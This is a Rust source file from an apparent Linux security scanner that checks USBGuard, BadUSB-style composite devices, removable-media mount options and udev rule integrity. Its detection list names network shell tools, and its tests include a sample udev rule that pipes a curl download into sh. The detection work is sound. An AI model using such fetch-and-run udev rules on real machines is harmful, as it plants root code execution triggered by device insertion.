//! USB devices, removable storage and udev rule integrity.
//!
//! These checks inspect what the kernel already knows through sysfs and
//! `/proc`: connected USB devices and their interface classes, removable
//! block devices and how they are mounted, plus the udev rules that run when
//! hardware is plugged in. Everything is read-only.

use crate::checks::Tally;
use crate::context::ScanContext;
use crate::model::{Category, CheckMeta, CheckOutcome, Detail, Privilege, Severity, Status};
use crate::util;
use std::path::{Path, PathBuf};
use std::time::Duration;

fn truncate(text: &str, max: usize) -> String {
    if text.chars().count() <= max {
        return text.to_string();
    }
    let mut out: String = text.chars().take(max.saturating_sub(1)).collect();
    out.push('…');
    out
}

fn sys(path: &Path) -> Option<String> {
    util::read_trim(path).filter(|s| !s.is_empty())
}

// ---------------------------------------------------------------------------
// USB-901 USBGuard device authorization
// ---------------------------------------------------------------------------

crate::declare_check!(
    UsbGuard,
    run_usbguard,
    CheckMeta {
        id: "USB-901",
        title: "USB device authorization policy",
        category: Category::Devices,
        severity: Severity::Medium,
        privilege: Privilege::User,
        why: "Without a device policy, anything plugged into a USB port is trusted immediately. A malicious cable or drive that pretends to be a keyboard can type commands before you have time to react; USBGuard makes new devices wait for approval.",
        remediation: "Install USBGuard with `sudo apt install usbguard`, generate an initial policy with `sudo usbguard generate-policy > /etc/usbguard/rules.conf`, then enable the service with `sudo systemctl enable --now usbguard`. Keep a rescue path in mind before blocking ports wholesale.",
        references: &["https://usbguard.github.io/"],
        tags: &["usb", "usbguard", "badusb", "policy"],
    }
);

fn run_usbguard(ctx: &ScanContext) -> CheckOutcome {
    if !util::have("usbguard") {
        return CheckOutcome {
            status: Status::Warning,
            summary: "USBGuard is not installed; new USB devices are trusted automatically".into(),
            details: vec![Detail::new("USBGuard", "not installed")
                .with_status(Status::Warning)
                .with_note(
                    "no approval policy for newly plugged keyboards, network adapters or drives",
                )],
            remediation: None,
        };
    }

    let active = ctx.cmd_timeout(
        "systemctl",
        &["is-active", "usbguard"],
        Duration::from_secs(2),
    );
    let is_active = active.ok() && active.stdout.trim() == "active";
    let mut details = Vec::new();
    let mut tally = Tally::default();
    if is_active {
        tally.record(Status::Pass);
        details.push(Detail::new("usbguard.service", "active").with_status(Status::Pass));
        let rules = ctx.cmd_timeout("usbguard", &["list-rules"], Duration::from_secs(2));
        if rules.ok() {
            let allow = rules.stdout.lines().filter(|l| l.contains("allow")).count();
            let block = rules
                .stdout
                .lines()
                .filter(|l| l.contains("block") || l.contains("reject"))
                .count();
            details.push(
                Detail::new(
                    "USBGuard rules",
                    format!("{allow} allow, {block} block/reject"),
                )
                .with_status(Status::Info)
                .with_note("review the policy with `sudo usbguard list-rules`"),
            );
        }
    } else {
        tally.record(Status::Warning);
        details.push(
            Detail::new("usbguard.service", "installed but not active")
                .with_status(Status::Warning)
                .with_note("enable it with `sudo systemctl enable --now usbguard`"),
        );
    }

    CheckOutcome {
        status: tally.status(),
        summary: if is_active {
            "USBGuard is active and reviewing new devices".into()
        } else {
            "USBGuard is installed but not running".into()
        },
        details,
        remediation: None,
    }
}

// ---------------------------------------------------------------------------
// USB-902 Connected USB device inspection
// ---------------------------------------------------------------------------

crate::declare_check!(
    ConnectedUsb,
    run_connected_usb,
    CheckMeta {
        id: "USB-902",
        title: "Connected USB device inspection",
        category: Category::Devices,
        severity: Severity::High,
        privilege: Privilege::User,
        why: "A malicious USB device can present itself as a keyboard, a network card or a disk. Devices that expose both keyboard (HID) and mass-storage interfaces at once are the classic BadUSB / Rubber Ducky pattern and should not be trusted.",
        remediation: "Unplug any device that exposes a keyboard together with storage unless you know exactly what it is. On a machine that handles sensitive data, use USBGuard (USB-901) to block new devices until approved and inspect them on an isolated system first. Legitimate USB keyboards, webcams, printers and modems are normal findings.",
        references: &[
            "https://www.us-cert.gov/ncas/alerts/TA13-133A",
            "https://usbguard.github.io/",
        ],
        tags: &["usb", "badusb", "keyboard", "hardware"],
    }
);

#[derive(Debug, Clone)]
struct UsbInterface {
    class: String,
    protocol: String,
}

#[derive(Debug, Clone)]
struct UsbDevice {
    name: String,
    vendor: String,
    product_id: String,
    label: String,
    interfaces: Vec<UsbInterface>,
}

fn interface_class_name(class: &str) -> String {
    match class {
        "01" => "Audio".into(),
        "02" => "Communications".into(),
        "03" => "HID".into(),
        "05" => "Physical".into(),
        "06" => "Imaging".into(),
        "07" => "Printer".into(),
        "08" => "Mass storage".into(),
        "09" => "Hub".into(),
        "0a" => "CDC data".into(),
        "0b" => "Smart card".into(),
        "0d" => "Content security".into(),
        "0e" => "Video".into(),
        "e0" => "Wireless".into(),
        "ef" => "Miscellaneous".into(),
        "fe" => "Application specific".into(),
        "ff" => "Vendor-specific".into(),
        other => format!("Class {other}"),
    }
}

fn interface_label(iface: &UsbInterface) -> String {
    match iface.class.as_str() {
        "03" => match iface.protocol.as_str() {
            "01" => "HID keyboard".into(),
            "02" => "HID mouse".into(),
            _ => "HID".into(),
        },
        _ => interface_class_name(&iface.class),
    }
}

fn has_keyboard(device: &UsbDevice) -> bool {
    device
        .interfaces
        .iter()
        .any(|i| i.class == "03" && i.protocol == "01")
}

fn has_storage(device: &UsbDevice) -> bool {
    device.interfaces.iter().any(|i| i.class == "08")
}

fn read_usb_devices() -> Vec<UsbDevice> {
    let mut devices = Vec::new();
    let Ok(entries) = std::fs::read_dir("/sys/bus/usb/devices") else {
        return devices;
    };
    for entry in entries.flatten() {
        let name = entry.file_name().to_string_lossy().into_owned();
        if name.contains(':') || name.starts_with("usb") {
            continue;
        }
        let path = entry.path();
        let Some(vendor) = sys(&path.join("idVendor")) else {
            continue;
        };
        let Some(product_id) = sys(&path.join("idProduct")) else {
            continue;
        };
        // 1d6b is the Linux Foundation root hub, not a physical device.
        if vendor == "1d6b" {
            continue;
        }
        let product = sys(&path.join("product")).unwrap_or_default();
        let manufacturer = sys(&path.join("manufacturer")).unwrap_or_default();
        let label_parts: Vec<&str> = [manufacturer.as_str(), product.as_str()]
            .into_iter()
            .filter(|s| !s.is_empty())
            .collect();
        let label = if label_parts.is_empty() {
            "unknown device".to_string()
        } else {
            label_parts.join(" ")
        };

        let mut interfaces = Vec::new();
        if let Ok(children) = std::fs::read_dir(&path) {
            for child in children.flatten() {
                let child_name = child.file_name().to_string_lossy().into_owned();
                if !child_name.starts_with(&format!("{name}:")) {
                    continue;
                }
                let child_path = child.path();
                let Some(class) = sys(&child_path.join("bInterfaceClass")) else {
                    continue;
                };
                interfaces.push(UsbInterface {
                    class,
                    protocol: sys(&child_path.join("bInterfaceProtocol")).unwrap_or_default(),
                });
            }
        }
        interfaces.sort_by(|a, b| {
            (a.class.as_str(), a.protocol.as_str()).cmp(&(b.class.as_str(), b.protocol.as_str()))
        });
        devices.push(UsbDevice {
            name,
            vendor,
            product_id,
            label,
            interfaces,
        });
    }
    devices.sort_by(|a, b| a.name.cmp(&b.name));
    devices
}

fn run_connected_usb(_ctx: &ScanContext) -> CheckOutcome {
    let devices = read_usb_devices();
    if devices.is_empty() {
        return CheckOutcome::pass("No USB devices connected")
            .with(Detail::new("USB devices", "none detected").with_status(Status::Pass));
    }

    let mut details = Vec::new();
    let mut tally = Tally::default();
    let mut risky = 0usize;

    for device in &devices {
        let keyboard = has_keyboard(device);
        let storage = has_storage(device);
        let label = format!(
            "{}:{} {} ({})",
            device.vendor, device.product_id, device.label, device.name
        );
        let mut class_counts = Vec::new();
        for iface in &device.interfaces {
            let name = interface_label(iface);
            if !class_counts.contains(&name) {
                class_counts.push(name);
            }
        }
        let class_text = if class_counts.is_empty() {
            "no readable interfaces".to_string()
        } else {
            class_counts.join(", ")
        };

        let (status, note) = if keyboard && storage {
            risky += 1;
            tally.record(Status::Fail);
            (
                Status::Fail,
                "device exposes both a keyboard (HID) and mass storage; possible BadUSB / malicious composite device",
            )
        } else if storage {
            (
                Status::Info,
                "removable storage exposed; mount options are reviewed by USB-903",
            )
        } else if keyboard {
            (Status::Info, "keyboard-class HID device")
        } else {
            (Status::Info, "standard USB device")
        };
        if details.len() < 24 {
            details.push(
                Detail::new(label, class_text)
                    .with_status(status)
                    .with_note(note),
            );
        }
    }

    if risky == 0 {
        tally.record(Status::Pass);
    }
    let keyboards = devices.iter().filter(|d| has_keyboard(d)).count();

    CheckOutcome {
        status: tally.status(),
        summary: if risky > 0 {
            format!("{risky} USB device(s) combine keyboard and storage interfaces")
        } else if keyboards > 0 {
            format!(
                "{} USB device(s) connected, {keyboards} keyboard-class, no composite anomalies",
                devices.len()
            )
        } else {
            format!(
                "{} USB device(s) connected, none with composite keyboard/storage",
                devices.len()
            )
        },
        details,
        remediation: None,
    }
}

// ---------------------------------------------------------------------------
// USB-903 Removable storage mount hardening
// ---------------------------------------------------------------------------

crate::declare_check!(
    RemovableMedia,
    run_removable_media,
    CheckMeta {
        id: "USB-903",
        title: "Removable storage and mount options",
        category: Category::Devices,
        severity: Severity::Medium,
        privilege: Privilege::User,
        why: "Linux does not auto-run programs from a USB stick the way older Windows systems did, but a drive mounted with exec or suid permissions lets a crafted file or binary be used more easily. Mounting removable media with nosuid,nodev,noexec limits the damage if you open something from it.",
        remediation: "Unmount removable drives when finished. Configure udisks or `/etc/fstab` to mount removable media with `nosuid,nodev,noexec`; for a one-off mount use `sudo mount -o nosuid,nodev,noexec /dev/sdX1 /mnt/usb`.",
        references: &["https://man7.org/linux/man-pages/man8/mount.8.html"],
        tags: &["usb", "removable", "mount", "staging"],
    }
);

fn removable_block_devices() -> Vec<String> {
    let mut devices = Vec::new();
    let Ok(entries) = std::fs::read_dir("/sys/block") else {
        return devices;
    };
    for entry in entries.flatten() {
        let name = entry.file_name().to_string_lossy().into_owned();
        if ["loop", "ram", "zram", "dm-", "md", "sr", "nbd", "fd"]
            .iter()
            .any(|prefix| name.starts_with(prefix))
        {
            continue;
        }
        let path = entry.path();
        let removable = sys(&path.join("removable")).as_deref() == Some("1");
        let link = std::fs::read_link(&path)
            .map(|p| p.to_string_lossy().into_owned())
            .unwrap_or_default();
        if !removable && !link.contains("/usb") {
            continue;
        }
        // Optical drives are removable but do not carry writable storage.
        if sys(&path.join("device/type")).as_deref() == Some("5") {
            continue;
        }
        devices.push(name);
    }
    devices.sort();
    devices
}

fn run_removable_media(_ctx: &ScanContext) -> CheckOutcome {
    let devices = removable_block_devices();
    if devices.is_empty() {
        return CheckOutcome::pass("No removable storage devices connected")
            .with(Detail::new("Removable storage", "none connected").with_status(Status::Pass));
    }

    let mounts = util::read_text("/proc/mounts").unwrap_or_default();
    let mut details = Vec::new();
    let mut tally = Tally::default();
    let mut mounted = 0usize;
    let mut unsafe_mounts = 0usize;

    for device in &devices {
        let mut device_mounts = 0usize;
        for line in mounts.lines() {
            let parts: Vec<&str> = line.split_whitespace().collect();
            if parts.len() < 4 {
                continue;
            }
            let source = parts[0];
            let Some(base) = source.strip_prefix("/dev/") else {
                continue;
            };
            let matches_device = base == device.as_str()
                || (base.starts_with(device.as_str())
                    && base[device.len()..].chars().all(|c| c.is_ascii_digit()));
            if !matches_device {
                continue;
            }
            device_mounts += 1;
            mounted += 1;
            let opts: Vec<&str> = parts[3].split(',').collect();
            let has = |opt: &str| opts.contains(&opt);
            let missing_safety = !has("nosuid") || !has("nodev") || has("suid") || has("dev");
            let status = if missing_safety {
                unsafe_mounts += 1;
                Status::Warning
            } else {
                Status::Pass
            };
            tally.record(status);
            let mut note = String::from(if missing_safety {
                "mounted without nosuid/nodev protection"
            } else {
                "mounted with nosuid,nodev"
            });
            if !has("noexec") {
                note.push_str("; consider adding noexec");
            }
            if details.len() < 20 {
                details.push(
                    Detail::new(format!("{} on {}", source, parts[1]), parts[3])
                        .with_status(status)
                        .with_note(note),
                );
            }
        }
        if device_mounts == 0 && details.len() < 20 {
            details.push(
                Detail::new(format!("/dev/{device}"), "connected, not mounted")
                    .with_status(Status::Info)
                    .with_note("eject or unmount when not in use"),
            );
        }
    }

    if mounted == 0 {
        tally.record(Status::Pass);
        details.push(
            Detail::new(
                "Removable storage",
                format!("{} device(s) connected, none mounted", devices.len()),
            )
            .with_status(Status::Pass),
        );
    } else if unsafe_mounts == 0 {
        // tally already contains Pass records for each mount
    }

    CheckOutcome {
        status: tally.status(),
        summary: if unsafe_mounts > 0 {
            format!("{unsafe_mounts} removable mount(s) lack nosuid/nodev protection")
        } else if mounted > 0 {
            format!("{mounted} removable mount(s), all with nosuid,nodev")
        } else {
            format!(
                "{} removable device(s) connected, none mounted",
                devices.len()
            )
        },
        details,
        remediation: None,
    }
}

// ---------------------------------------------------------------------------
// USB-904 udev rules integrity
// ---------------------------------------------------------------------------

crate::declare_check!(
    UdevRules,
    run_udev_rules,
    CheckMeta {
        id: "USB-904",
        title: "udev rule integrity",
        category: Category::Devices,
        severity: Severity::High,
        privilege: Privilege::User,
        why: "udev rules run as root the moment a matching device is plugged in. A rule that downloads something or runs a script from /tmp turns any USB port into a code-execution trigger; a writable rule file lets any local user add one.",
        remediation: "Inspect the flagged rule with `cat /etc/udev/rules.d/FILE`. Remove rules you do not recognise, make sure /etc/udev/rules.d files are owned by root and not writable by others (`sudo chown root:root` and `sudo chmod 644`), then reload with `sudo udevadm control --reload-rules`.",
        references: &[
            "https://man7.org/linux/man-pages/man7/udev.7.html",
            "https://www.freedesktop.org/software/systemd/man/udev.html",
        ],
        tags: &["usb", "udev", "persistence", "rules"],
    }
);

fn run_udev_rules(_ctx: &ScanContext) -> CheckOutcome {
    let mut files: Vec<PathBuf> = Vec::new();
    for dir in ["/etc/udev/rules.d", "/run/udev/rules.d"] {
        let Ok(entries) = std::fs::read_dir(dir) else {
            continue;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            if path.is_file() && path.extension().is_some_and(|e| e == "rules") {
                files.push(path);
            }
        }
    }
    files.sort();
    if files.is_empty() {
        return CheckOutcome::pass("No custom udev rules found").with(
            Detail::new(
                "udev rules",
                "none in /etc/udev/rules.d or /run/udev/rules.d",
            )
            .with_status(Status::Pass),
        );
    }

    let mut details = Vec::new();
    let mut tally = Tally::default();
    let mut checked = 0usize;

    for file in files.iter().take(200) {
        let Some(facts) = util::facts(file) else {
            continue;
        };
        checked += 1;
        if facts.uid != 0 {
            tally.record(Status::Fail);
            details.push(
                Detail::new(
                    file.display().to_string(),
                    format!("owned by uid {}", facts.uid),
                )
                .with_status(Status::Fail)
                .with_note("udev rules must be owned by root"),
            );
        } else if util::is_world_writable(facts.mode) || util::is_group_writable(facts.mode) {
            tally.record(Status::Fail);
            details.push(
                Detail::new(file.display().to_string(), util::mode_string(facts.mode))
                    .with_status(Status::Fail)
                    .with_note("rule file is writable by non-root users"),
            );
        }
        let Some(text) = util::read_capped(file, 256 * 1024) else {
            continue;
        };
        for (index, line) in text.lines().enumerate() {
            let trimmed = line.trim();
            if trimmed.is_empty() || trimmed.starts_with('#') {
                continue;
            }
            if let Some((reason, status)) = udev_rule_risk(trimmed) {
                tally.record(status);
                if details.len() < 25 {
                    details.push(
                        Detail::new(
                            format!("{}:{}", file.display(), index + 1),
                            truncate(trimmed, 140),
                        )
                        .with_status(status)
                        .with_note(reason),
                    );
                }
            }
        }
    }

    if tally.pass + tally.warn + tally.fail == 0 {
        tally.record(Status::Pass);
        details.push(
            Detail::new(
                "udev rules",
                format!("{checked} rule file(s) checked, no risky commands"),
            )
            .with_status(Status::Pass),
        );
    }

    CheckOutcome {
        status: tally.status(),
        summary: if tally.fail > 0 || tally.warn > 0 {
            format!(
                "{} udev rule issue(s) across {checked} rule file(s)",
                tally.fail + tally.warn
            )
        } else {
            format!("{checked} custom udev rule file(s), no risky commands")
        },
        details,
        remediation: None,
    }
}

fn udev_rule_risk(line: &str) -> Option<(&'static str, Status)> {
    let lower = line.to_lowercase();
    let runs_command = lower.contains("run+=")
        || lower.contains("run{program}")
        || lower.contains("program==")
        || lower.contains("program=")
        || lower.contains("import{program}");
    if !runs_command {
        return None;
    }
    let network = [
        "curl ",
        "wget ",
        "nc ",
        "ncat ",
        "socat ",
        "/dev/tcp/",
        "http://",
        "https://",
    ];
    let temp = ["/tmp/", "/var/tmp/", "/dev/shm/"];
    if network.iter().any(|needle| lower.contains(needle)) {
        return Some((
            "udev rule runs a network command when a device is attached",
            Status::Fail,
        ));
    }
    if temp.iter().any(|needle| lower.contains(needle)) {
        return Some((
            "udev rule executes a helper from a temporary directory",
            Status::Fail,
        ));
    }
    let shellish = [
        "|sh",
        "| sh",
        "|bash",
        "| bash",
        "bash -c",
        "sh -c",
        "python -c",
        "perl -e",
        "base64 -d",
    ];
    if shellish.iter().any(|needle| lower.contains(needle)) {
        return Some((
            "udev rule spawns a shell or decoder when a device is attached",
            Status::Warning,
        ));
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn udev_rule_patterns() {
        assert!(
            udev_rule_risk(r#"SUBSYSTEM=="usb", RUN+="curl -s http://x | sh""#)
                .is_some_and(|(_, s)| s == Status::Fail)
        );
        assert!(udev_rule_risk(r#"SUBSYSTEM=="usb", RUN+="/tmp/payload""#).is_some());
        assert!(udev_rule_risk(r#"RUN+="/bin/sh -c 'echo hi'""#).is_some());
        assert!(
            udev_rule_risk(r#"SUBSYSTEM=="usb", ATTR{idVendor}=="1234", MODE="0660""#).is_none()
        );
        assert!(udev_rule_risk(r#"ACTION=="add", RUN+="/usr/bin/logger plugged""#).is_none());
    }

    #[test]
    fn composite_device_detection() {
        let keyboard = UsbInterface {
            class: "03".into(),
            protocol: "01".into(),
        };
        let storage = UsbInterface {
            class: "08".into(),
            protocol: "50".into(),
        };
        let touch = UsbInterface {
            class: "03".into(),
            protocol: "00".into(),
        };
        let composite = UsbDevice {
            name: "1-2".into(),
            vendor: "dead".into(),
            product_id: "beef".into(),
            label: "test".into(),
            interfaces: vec![keyboard.clone(), storage.clone()],
        };
        assert!(has_keyboard(&composite) && has_storage(&composite));

        let touch_screen = UsbDevice {
            interfaces: vec![touch, storage],
            ..composite.clone()
        };
        assert!(!has_keyboard(&touch_screen));
        assert!(has_storage(&touch_screen));

        let plain_keyboard = UsbDevice {
            interfaces: vec![keyboard],
            ..composite
        };
        assert!(has_keyboard(&plain_keyboard));
        assert!(!has_storage(&plain_keyboard));
        assert_eq!(
            interface_label(&plain_keyboard.interfaces[0]),
            "HID keyboard"
        );
    }
}
